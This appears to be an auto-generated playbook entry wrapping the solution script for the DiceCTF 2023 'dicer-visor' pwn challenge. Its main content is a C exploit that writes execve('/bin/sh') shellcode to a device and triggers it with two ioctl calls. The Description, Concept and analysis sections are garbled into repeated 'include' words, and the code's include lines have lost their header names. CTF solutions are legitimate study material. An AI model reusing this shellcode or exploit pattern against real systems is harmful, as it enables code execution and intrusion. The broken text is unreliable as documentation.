# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-772293CBF301EE59`
> Repository: DiceGang/dicectf-2023-challenges
> Original path: pwn/dicer-visor/solution/SOLVE.c
> Source: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/dicer-visor/solution/SOLVE.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Dicectf 2023 Challenges
**Difficulty:** 

## Description

include  include  include  include  include  include  include  include  include  include  include

## Concept

include  include  include  include  include  include  include  include  include  include  include

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation

## Phases

### analysis: Review the documented script

include  include  include  include  include  include  include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```c
// clang -O1 SOLVE.c -static -o solve.elf

#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

// execve("/bin/sh")
uint8_t shellcode[] = {0x6a, 0x68, 0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x2f, 0x2f, 0x73, 0x50, 0x48, 0x89, 0xe7, 0x68, 0x72, 0x69, 0x1, 0x1, 0x81, 0x34, 0x24, 0x1, 0x1, 0x1, 0x1, 0x31, 0xf6, 0x56, 0x6a, 0x8, 0x5e, 0x48, 0x1, 0xe6, 0x56, 0x48, 0x89, 0xe6, 0x31, 0xd2, 0x6a, 0x3b, 0x58, 0xf, 0x5};

int main() {
  int fd = open("/dev/exploited-device", O_RDWR | O_CLOEXEC);

  write(fd, shellcode, sizeof(shellcode));
  ioctl(fd, 0xdead, NULL);
  ioctl(fd, 0xbeef, NULL);
  __asm__("noop: nop;"
          "jmp noop;");

  return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `DiceGang/dicectf-2023-challenges`
- Path: `pwn/dicer-visor/solution/SOLVE.c`
- Commit: `938afcc0a09a2bebedd5d1c18d13b363ff1d54c7`
- URL: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/dicer-visor/solution/SOLVE.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
